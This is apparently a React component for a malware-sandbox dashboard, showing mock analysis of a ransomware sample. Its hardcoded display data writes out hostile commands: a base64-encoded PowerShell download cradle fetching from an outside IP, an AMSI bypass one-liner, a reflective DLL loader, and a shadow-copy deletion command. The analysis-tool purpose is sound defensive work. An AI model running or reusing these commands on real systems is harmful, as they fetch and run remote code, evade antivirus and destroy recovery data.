import React, { useState } from 'react';
import {
  Play,
  RotateCcw,
  Camera,
  AlertOctagon,
  Clock,
  Terminal,
  ShieldAlert,
  Globe,
  Grid,
  Key,
  FolderDown,
  Binary,
  Layers,
  Copy,
  Zap,
  Calculator,
  Search,
  Check,
} from 'lucide-react';
import {
  SessionInfo,
  ProcessNode,
  NetworkSinkEntry,
  VerdictSummary,
  EventSeverity,
} from '../../../../frontend/src/types/telemetry';

export interface SplitCockpitProps {
  session?: SessionInfo;
  verdict?: VerdictSummary;
  processTree?: ProcessNode[];
  networkSinks?: NetworkSinkEntry[];
  onPanicKill?: () => void;
  onOpenScoreProvenance?: () => void;
  onOpenCyberChef?: (payload?: string) => void;
}

export const SplitCockpit: React.FC<SplitCockpitProps> = ({
  session,
  verdict,
  processTree,
  networkSinks,
  onPanicKill,
  onOpenScoreProvenance,
  onOpenCyberChef,
}) => {
  const sampleName = session?.sample?.name || 'IronChain.exe';
  const osName = session?.osProfile || '🪟 Windows 10 x64 (21H2)';
  const threatScore = verdict?.score ?? 100;

  const [activeTab, setActiveTab] = useState<'dag' | 'net' | 'files' | 'script' | 'rwx' | 'mitre' | 'honey'>('dag');
  const [isPlaying, setIsPlaying] = useState(false);
  const [activeNetStreamTab, setActiveNetStreamTab] = useState<'headers' | 'hex' | 'tls'>('headers');
  const [selectedStream, setSelectedStream] = useState<boolean>(false);
  const [isHalted, setIsHalted] = useState<boolean>(false);
  const [copied, setCopied] = useState<boolean>(false);

  const handlePanicKill = () => {
    setIsHalted(true);
    if (onPanicKill) {
      onPanicKill();
    } else {
      alert('☠️ [EMERGENCY PANIC KILL] Dispatched SIGKILL to QEMU microVM in 3.4ms! Hypervisor core written to /var/log/malvim/panic.core');
    }
  };

  const handleGuestAction = (action: string) => {
    alert(`Guest Action dispatched: ${action}`);
  };

  const handleCopy = (text: string) => {
    navigator.clipboard.writeText(text);
    setCopied(true);
    setTimeout(() => setCopied(false), 1500);
  };

  return (
    <div className="flex-1 flex flex-col overflow-hidden bg-[#06090F] select-none font-sans">
      {/* 1. Cockpit Header Bar */}
      <div className="h-10 bg-[#0B0F17] border-b border-slate-800/80 px-4 flex items-center justify-between flex-shrink-0">
        <div className="flex items-center gap-3">
          <span className="font-bold text-white text-xs">{sampleName}</span>
          <span className="font-mono text-[11px] px-2 py-0.5 rounded bg-[#0F172A] border border-slate-800 text-slate-300">
            {osName}
          </span>
          <button
            onClick={onOpenScoreProvenance || (() => alert('Score Provenance: 100/100 (Suricata +40, CAPA +30, Canary +20, YARA +10)'))}
            className="inline-flex items-center gap-1.5 px-2 py-0.5 rounded bg-red-500/15 text-red-400 border border-red-500/40 font-mono text-[11px] font-bold hover:bg-red-500/25 cursor-pointer transition-colors"
            title="Click to view Mathematical Score Provenance Breakdown"
          >
            <span>🔴 MALICIOUS {threatScore}/100</span>
            <Calculator className="w-3 h-3 text-red-300" />
          </button>
        </div>

        <div className="flex items-center gap-2">
          <button
            onClick={() => handleGuestAction('Ctrl+Alt+Del')}
            className="px-2.5 py-1 rounded bg-[#0F172A] hover:bg-slate-800 text-slate-300 border border-slate-800 text-[11px] font-mono cursor-pointer transition-colors"
          >
            Ctrl+Alt+Del
          </button>
          <button
            onClick={() => handleGuestAction('+60s Extended Time')}
            className="px-2.5 py-1 rounded bg-[#0F172A] hover:bg-slate-800 text-cyan-400 border border-slate-800 text-[11px] font-mono cursor-pointer transition-colors"
          >
            +60s Time
          </button>
          <button
            onClick={() => handleGuestAction('Screenshot Frame')}
            className="px-2.5 py-1 rounded bg-[#0F172A] hover:bg-slate-800 text-slate-300 border border-slate-800 text-[11px] font-mono cursor-pointer transition-colors inline-flex items-center gap-1"
          >
            <Camera className="w-3 h-3" />
            Screenshot
          </button>
          <button
            onClick={handlePanicKill}
            className="px-2.5 py-1 rounded bg-red-500/20 hover:bg-red-500/30 text-red-400 border border-red-500/60 text-[11px] font-mono font-bold cursor-pointer transition-colors inline-flex items-center gap-1"
            title="Emergency Panic Kill (<10ms SIGKILL)"
          >
            <AlertOctagon className="w-3 h-3" />
            ☠️ Panic Kill (&lt;10ms)
          </button>
        </div>
      </div>

      {/* 2. Split Workspace (55% / 45%) */}
      <div className="flex-1 flex overflow-hidden">
        {/* Left: QEMU RFB Screen + VM Quick-Action Bar + Playback Scrubber */}
        <div className="w-[55%] border-r border-slate-800/80 flex flex-col bg-[#020408] overflow-hidden">
          {/* VNC Monitor Container */}
          <div className="flex-1 p-3 flex items-center justify-center bg-[radial-gradient(circle_at_center,_#0B1120_0%,_#03060B_100%)] overflow-hidden">
            <div className="w-full h-full max-w-[960px] max-h-[580px] bg-black border border-slate-800 rounded-lg flex flex-col overflow-hidden shadow-[0_8px_30px_rgba(0,0,0,0.8),0_0_1px_rgba(6,182,212,0.4)]">
              {/* Virtual OS Titlebar */}
              <div className="h-6 bg-[#0F172A] border-b border-slate-800 px-3 flex items-center justify-between text-[11px] font-mono text-slate-400">
                <span>QEMU KVM Windows 10 x64 RFB Display (1920x1080 @ 60fps)</span>
                <span className={isHalted ? 'text-red-400 flex items-center gap-1.5' : 'text-emerald-400 flex items-center gap-1.5'}>
                  <span className={`w-1.5 h-1.5 rounded-full ${isHalted ? 'bg-red-400' : 'bg-emerald-400 animate-pulse'}`} />
                  {isHalted ? 'MicroVM: HALTED (SIGKILL)' : 'VirtIO Channel: CONNECTED'}
                </span>
              </div>

              {/* Simulated Guest Execution Canvas */}
              <div className="flex-1 bg-[#06090F] p-4 font-mono text-[11px] text-cyan-300 leading-relaxed overflow-y-auto">
                <p className="text-red-400 font-bold">[SECURITY ALERT] Process spawn detected: <span className="text-amber-400">C:\Users\admin\Desktop\IronChain.exe (PID: 7540)</span></p>
                <p className="text-slate-500">[00:02.1] Shadow copy purge dispatched via vssadmin.exe Delete Shadows /All /Quiet</p>
                <p className="text-slate-500">[00:03.4] Injected shellcode into svchost.exe (PID: 3810)</p>
                <p className="text-slate-500">[00:04.2] Outbound HTTP beacon: <span className="text-amber-300">http://103.224.182.251/gate.php</span> (100% Match IronChain C2)</p>
                <p className="text-red-400 font-bold">[SURICATA IDS ALERT] ET MALWARE Win32/IronChain Ransomware Checkin (SID: 2024891)</p>
                <p className="text-amber-300 font-bold">[FILE DROP] %USERPROFILE%\Desktop\PLEASE_READ_ME.txt (Ransom Note)</p>
                <p className="text-purple-400 font-bold">[DECEPTION] Canary credentials accessed: ~/.aws/credentials by PID 7540</p>
                {isHalted && (
                  <p className="text-red-500 font-extrabold mt-2">[EMERGENCY HALT] QEMU microVM process killed. Memory checkpoint preserved to disk.</p>
                )}
              </div>
            </div>
          </div>

          {/* VM In-Guest Quick-Action Bar */}
          <div className="h-8 bg-[#071524] border-t border-[#143554] flex items-center justify-between px-3 font-mono text-[11px] flex-shrink-0">
            <div className="flex items-center gap-1.5">
              <button
                onClick={() => handleGuestAction('Ctrl+Alt+Del')}
                className="px-2 py-0.5 rounded bg-[#0d2238] hover:bg-[#143554] text-slate-300 border border-[#143554] cursor-pointer"
              >
                ⌨️ Ctrl+Alt+Del
              </button>
              <button
                onClick={() => handleGuestAction('Win Key')}
                className="px-2 py-0.5 rounded bg-[#0d2238] hover:bg-[#143554] text-slate-300 border border-[#143554] cursor-pointer"
              >
                🪟 Win Key
              </button>
              <button
                onClick={() => handleGuestAction('Paste clipboard')}
                className="px-2 py-0.5 rounded bg-[#0d2238] hover:bg-[#143554] text-slate-300 border border-[#143554] cursor-pointer"
              >
                📋 Paste to VM
              </button>
              <button
                onClick={() => handleGuestAction('Skip Sleep')}
                className="px-2 py-0.5 rounded bg-[#0d2238] hover:bg-[#143554] text-cyan-400 border border-[#143554] cursor-pointer"
              >
                ⚡ Skip Sleep
              </button>
            </div>
            <div className="flex items-center gap-1.5">
              <button
                onClick={() => handleGuestAction('Reboot VM')}
                className="px-2 py-0.5 rounded bg-[#0d2238] hover:bg-[#143554] text-slate-300 border border-[#143554] cursor-pointer"
              >
                🔄 Reboot
              </button>
              <button
                onClick={() => handleGuestAction('Snapshot PNG')}
                className="px-2 py-0.5 rounded bg-[#0d2238] hover:bg-[#143554] text-slate-300 border border-[#143554] cursor-pointer"
              >
                📸 Snapshot
              </button>
              <button
                onClick={handlePanicKill}
                className="px-2 py-0.5 rounded bg-red-500/25 hover:bg-red-500/35 text-red-400 border border-red-500/60 font-bold cursor-pointer"
                title="Instantaneous SIGKILL (<10ms)"
              >
                ☠️ Panic Kill
              </button>
            </div>
          </div>

          {/* 0.1s Time-Travel Playback Scrubber */}
          <div className="h-12 bg-[#0B0F17] border-t border-slate-800/80 px-4 flex items-center gap-3 flex-shrink-0">
            <button
              onClick={() => setIsPlaying(!isPlaying)}
              className="w-7 h-7 rounded-full bg-cyan-400 hover:bg-cyan-300 text-[#03131D] flex items-center justify-center font-bold cursor-pointer transition-all shadow-[0_0_8px_rgba(6,182,212,0.4)]"
            >
              {isPlaying ? '⏸' : '▶'}
            </button>

            <div className="flex-1 h-4 bg-[#04060A] border border-slate-800 rounded relative cursor-pointer overflow-hidden group">
              <div className="h-full w-[68%] bg-gradient-to-r from-cyan-500/20 to-cyan-500/40 border-r-2 border-cyan-400 relative">
                <span className="absolute left-[25%] top-0.5 bottom-0.5 w-[3px] bg-red-500 rounded shadow-[0_0_6px_#EF4444]" title="Malicious process spawned" />
                <span className="absolute left-[45%] top-0.5 bottom-0.5 w-[3px] bg-amber-400 rounded" title="Suspicious DNS query" />
                <span className="absolute left-[65%] top-0.5 bottom-0.5 w-[3px] bg-purple-400 rounded shadow-[0_0_6px_#C084FC]" title="Honeytoken accessed" />
              </div>
            </div>

            <span className="font-mono text-[11px] text-slate-400 flex items-center gap-1">
              <Clock className="w-3 h-3 text-cyan-400" />
              01:42.0 / 02:00.0
            </span>
          </div>
        </div>

        {/* Right: Causality Deck & Process Tree DAG */}
        <div className="w-[45%] flex flex-col bg-[#0B0F17] overflow-hidden relative">
          {/* Tabs */}
          <div className="h-9 bg-[#06090F] border-b border-slate-800/80 px-3 flex items-center gap-1 flex-shrink-0 overflow-x-auto">
            <button
              onClick={() => setActiveTab('dag')}
              className={`px-2.5 py-1.5 text-xs font-semibold cursor-pointer border-b-2 transition-all flex items-center gap-1.5 whitespace-nowrap ${
                activeTab === 'dag'
                  ? 'text-cyan-400 border-cyan-400 bg-cyan-500/5'
                  : 'text-slate-400 border-transparent hover:text-white'
              }`}
            >
              <Terminal className="w-3.5 h-3.5" />
              Processes (16)
            </button>

            <button
              onClick={() => setActiveTab('script')}
              className={`px-2.5 py-1.5 text-xs font-semibold cursor-pointer border-b-2 transition-all flex items-center gap-1.5 whitespace-nowrap ${
                activeTab === 'script'
                  ? 'text-amber-400 border-amber-400 bg-amber-500/5'
                  : 'text-slate-400 border-transparent hover:text-white'
              }`}
              title="Multi-Layer Recursive Script Peel View"
            >
              <Layers className="w-3.5 h-3.5" />
              Script Peel
            </button>

            <button
              onClick={() => setActiveTab('rwx')}
              className={`px-2.5 py-1.5 text-xs font-semibold cursor-pointer border-b-2 transition-all flex items-center gap-1.5 whitespace-nowrap ${
                activeTab === 'rwx'
                  ? 'text-red-400 border-red-400 bg-red-500/5'
                  : 'text-slate-400 border-transparent hover:text-white'
              }`}
              title="Virtual Memory Map & RWX Scanner"
            >
              <Zap className="w-3.5 h-3.5" />
              RWX Map
            </button>

            <button
              onClick={() => setActiveTab('net')}
              className={`px-2.5 py-1.5 text-xs font-semibold cursor-pointer border-b-2 transition-all flex items-center gap-1.5 whitespace-nowrap ${
                activeTab === 'net'
                  ? 'text-cyan-400 border-cyan-400 bg-cyan-500/5'
                  : 'text-slate-400 border-transparent hover:text-white'
              }`}
            >
              <Globe className="w-3.5 h-3.5" />
              Network (24)
            </button>

            <button
              onClick={() => setActiveTab('files')}
              className={`px-2.5 py-1.5 text-xs font-semibold cursor-pointer border-b-2 transition-all flex items-center gap-1.5 whitespace-nowrap ${
                activeTab === 'files'
                  ? 'text-cyan-400 border-cyan-400 bg-cyan-500/5'
                  : 'text-slate-400 border-transparent hover:text-white'
              }`}
            >
              <FolderDown className="w-3.5 h-3.5" />
              Files (4)
            </button>

            <button
              onClick={() => setActiveTab('mitre')}
              className={`px-2.5 py-1.5 text-xs font-semibold cursor-pointer border-b-2 transition-all flex items-center gap-1.5 whitespace-nowrap ${
                activeTab === 'mitre'
                  ? 'text-cyan-400 border-cyan-400 bg-cyan-500/5'
                  : 'text-slate-400 border-transparent hover:text-white'
              }`}
            >
              <Grid className="w-3.5 h-3.5" />
              MITRE
            </button>
          </div>

          {/* Tab Content */}
          <div className="flex-1 overflow-y-auto p-4">
            {/* TAB 1: Process Tree DAG */}
            {activeTab === 'dag' && (
              <div className="space-y-2">
                <div className="bg-[#0F172A] border-l-2 border-red-500 border-y border-r border-slate-800 rounded p-2.5 font-mono text-[11px]">
                  <div className="flex items-center justify-between mb-1">
                    <span className="font-bold text-cyan-400">PID 7540 · IronChain.exe</span>
                    <span className="text-[10px] px-1.5 py-0.5 rounded bg-red-500/20 text-red-400 font-bold">🔴 100/100 MALICIOUS</span>
                  </div>
                  <div className="text-white">C:\Users\admin\Desktop\IronChain.exe --drop-note</div>
                  <div className="flex items-center gap-3 text-[10px] text-slate-500 mt-1">
                    <span>Spawned: 00:01.2</span>
                    <span>Children: 3</span>
                    <span className="text-amber-400">RWX Section: 0x00400000</span>
                  </div>
                </div>

                <div className="ml-5 bg-[#0F172A] border-l-2 border-red-500 border-y border-r border-slate-800 rounded p-2.5 font-mono text-[11px]">
                  <div className="flex items-center justify-between mb-1">
                    <span className="font-bold text-red-400">PID 8912 · vssadmin.exe</span>
                    <span className="text-[10px] px-1.5 py-0.5 rounded bg-red-500/20 text-red-400 font-bold">🔴 INHIBIT RECOVERY</span>
                  </div>
                  <div className="text-white">vssadmin.exe Delete Shadows /All /Quiet</div>
                </div>

                <div className="ml-10 bg-[#0F172A] border-l-2 border-purple-400 border-y border-r border-slate-800 rounded p-2.5 font-mono text-[11px]">
                  <div className="flex items-center justify-between mb-1">
                    <span className="font-bold text-purple-400">PID 9104 · cmd.exe</span>
                    <span className="text-[10px] px-1.5 py-0.5 rounded bg-purple-500/20 text-purple-300 font-bold">🪤 HONEYTOKEN TRIPPED</span>
                  </div>
                  <div className="text-white">cmd.exe /c type C:\Users\admin\Desktop\PLEASE_READ_ME.txt</div>
                </div>
              </div>
            )}

            {/* TAB 2: Script Peel View */}
            {activeTab === 'script' && (
              <div className="space-y-3 font-mono text-[11px]">
                <div className="flex items-center justify-between">
                  <span className="text-amber-400 font-bold">📜 Multi-Layer Deobfuscation Stack (PID 7540)</span>
                  <button
                    onClick={() => onOpenCyberChef && onOpenCyberChef('SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwADMALgAyADIANAAuADEAOAAyAC4AMgA1ADEALwBnAGEAdABlAC4AcABoAHAAJwApAA==')}
                    className="px-2 py-0.5 rounded bg-cyan-500/20 text-cyan-400 border border-cyan-500/40 text-[10px] cursor-pointer hover:bg-cyan-500/30"
                  >
                    🔪 Open in CyberChef Studio
                  </button>
                </div>

                <div className="p-2.5 rounded bg-[#091a2b] border-l-3 border-red-500 border-y border-r border-slate-800 space-y-1">
                  <div className="text-red-400 font-bold text-[10px]">LAYER 1: RAW POWERSHELL COMMAND LINE</div>
                  <div className="text-slate-300 text-[10px] break-all">
                    powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwADMALgAyADIANAAuADEAOAAyAC4AMgA1ADEALwBnAGEAdABlAC4AcABoAHAAJwApAA==
                  </div>
                </div>

                <div className="p-2.5 rounded bg-[#091a2b] border-l-3 border-amber-400 border-y border-r border-slate-800 space-y-1">
                  <div className="text-amber-400 font-bold text-[10px]">LAYER 2: UNPACKED BASE64 DOWNLOAD CRADLE</div>
                  <div className="text-emerald-400 text-[10px] break-all">
                    IEX (New-Object Net.WebClient).DownloadString('http://103.224.182.251/gate.php')
                  </div>
                </div>

                <div className="p-2.5 rounded bg-[#091a2b] border-l-3 border-cyan-400 border-y border-r border-slate-800 space-y-1">
                  <div className="text-cyan-400 font-bold text-[10px]">LAYER 3: IN-MEMORY AMSI BYPASS HOOK</div>
                  <div className="text-slate-300 text-[10px] break-all">
                    [Ref.Assembly]::GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
                  </div>
                </div>

                <div className="p-2.5 rounded bg-[#091a2b] border-l-3 border-purple-400 border-y border-r border-slate-800 space-y-1">
                  <div className="text-purple-400 font-bold text-[10px]">LAYER 4: REFLECTIVE PE32 DLL LOADER</div>
                  <div className="text-white text-[10px] break-all">
                    [System.Reflection.Assembly]::Load([Convert]::FromBase64String('TVqQAAMAAAAEAAAA...')) -> IronChain.dll EntryPoint: 0x10001240
                  </div>
                </div>
              </div>
            )}

            {/* TAB 3: RWX Memory Map */}
            {activeTab === 'rwx' && (
              <div className="space-y-2 font-mono text-[11px]">
                <div className="p-2 rounded bg-red-500/20 border border-red-500/40 text-red-300 flex items-center justify-between">
                  <span className="font-bold text-[10px]">⚠ 1 RWX REGION DETECTED — REFLECTIVE LOADER CANDIDATE</span>
                  <button
                    onClick={() => alert('Extracted raw RWX memory section dump (96 KB)')}
                    className="px-2 py-0.5 rounded bg-red-500/30 text-white text-[10px]"
                  >
                    ⬇ Dump Section
                  </button>
                </div>

                <div className="overflow-x-auto">
                  <table className="w-full text-[10px] border-collapse">
                    <thead>
                      <tr className="border-b border-slate-800 text-slate-500 text-left">
                        <th className="p-1">RANGE</th>
                        <th className="p-1">PERMS</th>
                        <th className="p-1">SIZE</th>
                        <th className="p-1">ENTROPY / HEURISTIC</th>
                      </tr>
                    </thead>
                    <tbody className="divide-y divide-slate-800/60">
                      <tr className="bg-red-500/10">
                        <td className="p-1 font-bold text-white">0x00400000 - 0x00418000</td>
                        <td className="p-1"><span className="px-1 py-0.2 rounded bg-red-500 text-black font-extrabold text-[9px]">RWX</span></td>
                        <td className="p-1 text-slate-400">96 KB</td>
                        <td className="p-1 text-red-400">7.94 (Shellcode)</td>
                      </tr>
                      <tr>
                        <td className="p-1 text-slate-300">0x00420000 - 0x00434000</td>
                        <td className="p-1 text-amber-400">RW</td>
                        <td className="p-1 text-slate-400">80 KB</td>
                        <td className="p-1 text-slate-400">3.82 (Heap Canary)</td>
                      </tr>
                      <tr>
                        <td className="p-1 text-slate-300">0x7FFE0000 - 0x7FFE1000</td>
                        <td className="p-1 text-emerald-400">R</td>
                        <td className="p-1 text-slate-400">4 KB</td>
                        <td className="p-1 text-slate-400">1.10 (Shared Data)</td>
                      </tr>
                    </tbody>
                  </table>
                </div>
              </div>
            )}

            {/* TAB 4: Network */}
            {activeTab === 'net' && (
              <div className="space-y-1.5 font-mono text-[11px]">
                <div
                  onClick={() => setSelectedStream(true)}
                  className="bg-[#0F172A] hover:bg-[#14233c] border border-slate-800 rounded p-2 flex items-center justify-between cursor-pointer transition-colors"
                >
                  <span className="text-slate-300">HTTP POST: 103.224.182.251/gate.php</span>
                  <span className="text-red-400">C2 Beacon (Suricata Alert)</span>
                </div>
                <div className="bg-[#0F172A] border border-slate-800 rounded p-2 flex items-center justify-between">
                  <span className="text-slate-300">DNS: iron-vault-gate.cc</span>
                  <span className="text-red-400">103.224.182.251 (Sinkholed)</span>
                </div>
              </div>
            )}

            {/* TAB 5: Files */}
            {activeTab === 'files' && (
              <div className="space-y-2 font-mono text-[11px]">
                <div className="bg-[#0F172A] border border-slate-800 rounded p-2.5 flex items-center justify-between">
                  <div>
                    <div className="font-bold text-white">📄 PLEASE_READ_ME.txt</div>
                    <div className="text-slate-400 text-[10px]">%USERPROFILE%\Desktop\PLEASE_READ_ME.txt (1.4 KB)</div>
                  </div>
                  <button className="px-2 py-1 rounded bg-[#091522] border border-slate-700 text-cyan-400 text-[10px]">
                    ⬇ Download
                  </button>
                </div>
              </div>
            )}

            {/* TAB 6: MITRE */}
            {activeTab === 'mitre' && (
              <div className="grid grid-cols-2 gap-2 text-xs">
                <div className="bg-[#0F172A] border border-slate-800 rounded p-2.5">
                  <span className="font-bold text-cyan-400 text-[11px] block mb-1">Execution (TA0002)</span>
                  <div className="space-y-1 font-mono text-[11px]">
                    <div className="px-1.5 py-0.5 rounded bg-[#04060A] text-red-300 border border-red-500/30">T1059.003 Windows Command Shell</div>
                  </div>
                </div>
                <div className="bg-[#0F172A] border border-slate-800 rounded p-2.5">
                  <span className="font-bold text-cyan-400 text-[11px] block mb-1">Impact (TA0040)</span>
                  <div className="font-mono text-[11px]">
                    <div className="px-1.5 py-0.5 rounded bg-[#04060A] text-red-300 border border-red-500/30">T1486 Data Encrypted for Impact</div>
                  </div>
                </div>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};
